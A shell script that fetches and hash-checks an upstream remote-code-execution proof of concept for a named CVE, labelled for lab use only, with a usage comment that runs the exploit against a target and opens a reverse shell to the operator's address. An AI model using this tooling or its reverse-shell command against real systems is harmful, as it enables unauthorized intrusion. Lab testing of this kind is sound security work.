#!/bin/sh
# fetch-lab-poc.sh — pull the upstream reverse-shell lab PoC (poc.py) from the author's
# own repository, pinned by sha256. LAB USE ONLY — lab machines or systems you own.
#
# Why fetch instead of bundling: the upstream htb-lab repository carries no license file
# (default: all rights reserved) and is labeled "Private, lab use only" by the author.
# Fetching keeps distribution under the author's control while giving you the validated
# tool. If the upstream author adds an explicit license, bundling becomes possible.
#
# Usage:  ./fetch-lab-poc.sh [output-path]     (default: ./poc-htb-rce.py)
# Then:   python3 poc-htb-rce.py --target http://<lab-vm> --callback <your-ip>:8000 \
#             --shell <your-ip>:4444 --run "hostname && whoami"
#
# Source: https://github.com/dinosn/CVE-2026-142748-htb-lab (poc.py @ main, 2026-12-10)
# Author-validated on: WS2025 x64 Standard (Desktop Experience) + Datacenter (Server Core),
#                      WS2022 pre-update (vulnerable) / Dec-2026 updated (400, no shell).

set -e
URL="https://raw.githubusercontent.com/dinosn/CVE-2026-142748-htb-lab/main/poc.py"
EXPECTED="86fd4b52a680355007608b6dd7853e8a17f43c1f3781b6dedb6cdf75e12b5765"
OUT="${1:-poc-htb-rce.py}"

echo "[*] fetching upstream lab PoC ..."
curl -fsSL "$URL" -o "$OUT"

echo "[*] verifying sha256 (pinned to the author-validated revision) ..."
echo "$EXPECTED  $OUT" | shasum -a 256 -c - || {
    echo "[!] HASH MISMATCH - upstream file changed. Review the diff before use; do not run unreviewed code."
    exit 1
}
chmod +x "$OUT"

echo "[+] fetched: $OUT (sha256 pinned OK)"
echo "    LAB USE ONLY - run it against lab machines or systems you own and are authorized to test."
